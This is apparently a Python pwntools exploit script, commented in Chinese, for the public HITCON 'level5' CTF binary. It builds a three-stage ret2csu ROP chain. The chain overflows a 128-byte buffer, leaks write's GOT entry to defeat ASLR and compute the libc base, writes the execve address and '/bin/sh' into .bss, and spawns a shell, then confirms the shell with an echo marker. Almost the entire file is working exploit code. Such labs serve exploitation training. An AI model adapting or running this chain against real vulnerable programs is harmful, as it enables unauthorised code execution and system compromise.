"""公开 HITCON level5 样例的 ret2csu 利用脚本"""

import time
from pathlib import Path

from pwn import ELF, context, p64, process, u64

context.arch = "amd64"  # level5 为 64 位 x86 程序，地址和栈槽均为 8 字节
context.log_level = "error"  # 让终端聚焦于最终验证结果
ROOT = Path(__file__).resolve().parent
BIN = ROOT / "level5"
LIBC = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6", checksec=False)  # 与当前 WSL 目标进程配套的 x86-64 libc
ELF_BIN = ELF(str(BIN), checksec=False)
CSU_FRONT = 0x400600  # 搬运 r13/r14/r15 至 rdx/rsi/rdi 后进行间接调用的 gadget
CSU_END = 0x40061A  # 依次弹出 rbx、rbp、r12、r13、r14、r15 的 gadget
OFFSET = 0x80 + 8  # 128 字节缓冲区加 8 字节保存的 rbp


def csu(rbx, rbp, r12, r13, r14, r15, ret):
    """构造一次 CSU 间接调用；r13/r14/r15 会依次成为 rdx/rsi/rdi。"""
    payload = b"a" * OFFSET
    payload += p64(CSU_END)
    payload += b"".join(p64(x) for x in (rbx, rbp, r12, r13, r14, r15))
    payload += p64(CSU_FRONT)
    payload += b"a" * 0x38  # 跳过 CSU gadget 返回时恢复寄存器所消耗的栈槽
    return payload + p64(ret)


p = process(str(BIN), aslr=True)
p.recvuntil(b"Hello, World\n")

write_got = ELF_BIN.got["write"]
read_got = ELF_BIN.got["read"]
main = ELF_BIN.symbols["main"]
bss = ELF_BIN.bss()

# 第一阶段：write(1, write@got, 8) 泄露真实 write 地址并返回 main
p.send(csu(0, 1, write_got, 8, write_got, 1, main))
write_addr = u64(p.recvn(8))
libc_base = write_addr - LIBC.symbols["write"]
execve = libc_base + LIBC.symbols["execve"]
p.recvuntil(b"Hello, World\n")

# 第二阶段：read(0, .bss, 16) 将 execve 地址和 /bin/sh 写入可控内存
p.send(csu(0, 1, read_got, 16, bss, 0, main))
# shortcut: 依赖 0.2 秒本地调度等待；若高负载下失败，适当增大等待时间
time.sleep(0.2)
p.send(p64(execve) + b"/bin/sh\x00")
p.recvuntil(b"Hello, World\n")

# 第三阶段：解引用 .bss 中的 execve 指针，执行 execve("/bin/sh", NULL, NULL)
p.send(csu(0, 1, bss, 0, 0, bss + 8, main))
time.sleep(0.2)
p.sendline(b"echo EX2A_RETCsu_OK")
out = p.recvall(timeout=2)
if b"EX2A_RETCsu_OK" not in out:
    raise AssertionError(f"shell marker missing; output={out!r}")
print(f"PASS ret2csu libc={libc_base:#x}")
